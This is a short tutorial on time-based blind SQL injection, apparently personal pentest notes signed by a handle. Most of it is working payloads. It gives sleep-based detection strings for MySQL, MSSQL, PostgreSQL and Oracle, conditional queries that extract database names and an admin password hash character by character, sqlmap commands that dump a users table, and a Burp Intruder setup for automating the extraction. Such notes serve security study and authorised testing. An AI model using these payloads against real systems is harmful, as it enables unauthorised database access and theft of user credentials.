# Time-Based Blind SQL Injection

## Discovering Time-Based Blind SQLi

Time-based blind SQLi — no visual difference in the response at all. The only signal is response time. I inject a `SLEEP()` command and if the page takes significantly longer to respond, injection is confirmed.

### Detection

```sql
-- MySQL
?id=1 AND SLEEP(5)--
?id=1' AND SLEEP(5)--
?id=1" AND SLEEP(5)--

-- MSSQL
?id=1; WAITFOR DELAY '0:0:5'--

-- PostgreSQL
?id=1; SELECT pg_sleep(5)--

-- Oracle
?id=1 AND 1=1 AND DBMS_PIPE.RECEIVE_MESSAGE(('a'),5) FROM DUAL--
```

If the page takes 5 extra seconds to respond — time-based blind SQLi confirmed.

### Conditional time-based test

```sql
-- Sleep only if condition is true
?id=1 AND IF(1=1, SLEEP(5), 0)--    -- sleeps (condition true)
?id=1 AND IF(1=2, SLEEP(5), 0)--    -- doesn't sleep (condition false)
```

This confirms I have control over the condition — I can use it to extract data.

---

## Extracting Data From the Database Using a Time-Based Blind SQLi

Character extraction using conditional sleep:

```sql
-- Is the first char of database() equal to 'd'?
?id=1 AND IF(SUBSTRING(database(),1,1)='d', SLEEP(3), 0)--
-- 3-second delay → yes

-- Binary search on ASCII value
?id=1 AND IF(ASCII(SUBSTRING(database(),1,1))>100, SLEEP(3), 0)--
-- Delay → ASCII > 100

?id=1 AND IF(ASCII(SUBSTRING(database(),1,1))>110, SLEEP(3), 0)--
-- No delay → ASCII ≤ 110
-- ...continue binary search...
```

### Extracting admin password

```sql
-- Get password length first
?id=1 AND IF(LENGTH((SELECT password FROM users WHERE username='admin'))=32, SLEEP(3), 0)--
-- 3s delay → password is 32 chars (MD5 hash)

-- Extract each character
?id=1 AND IF(SUBSTRING(
  (SELECT password FROM users WHERE username='admin'),
  1,1)='5', SLEEP(3), 0)--
```

---

## Getting The Admin Password Using a Time-Based Blind SQLi

### Using SQLmap for time-based extraction

```bash
# SQLmap automatically detects and uses time-based techniques
sqlmap -u "http://targetsite.com/page?id=1" \
  --technique=T \        # T = time-based blind only
  --dbs

sqlmap -u "http://targetsite.com/page?id=1" \
  --technique=T \
  -D target_db -T users --dump

# Tune the time delay threshold
sqlmap -u "http://targetsite.com/page?id=1" \
  --time-sec=3 \         # wait 3 seconds for a "true" response
  --dbs
```

### Using Burp Intruder for time-based extraction

```
1. Craft payload: ?id=1 AND IF(ASCII(SUBSTRING((SELECT password FROM users LIMIT 0,1),§POS§,1))=§ASCII§, SLEEP(3), 0)--
2. Pitchfork attack:
   Position 1 (§POS§): 1 to password length
   Position 2 (§ASCII§): 32 to 126 (printable ASCII range)
3. After attack: sort by Response Time
   Requests with ~3+ second response time → true condition → character confirmed
```

### Important note on time-based detection

Network latency and server load affect timing. Use a sleep value high enough to distinguish from normal variation:

```
Normal response: ~200ms
SLEEP(3) = 3200ms response → clearly different
SLEEP(1) = 1200ms response → might be confused with slow server
```

Use `SLEEP(5)` or higher when the baseline response time is variable. SQLmap handles this automatically by calibrating the threshold.

---


_@kayShahbaaz (kayn0x)_
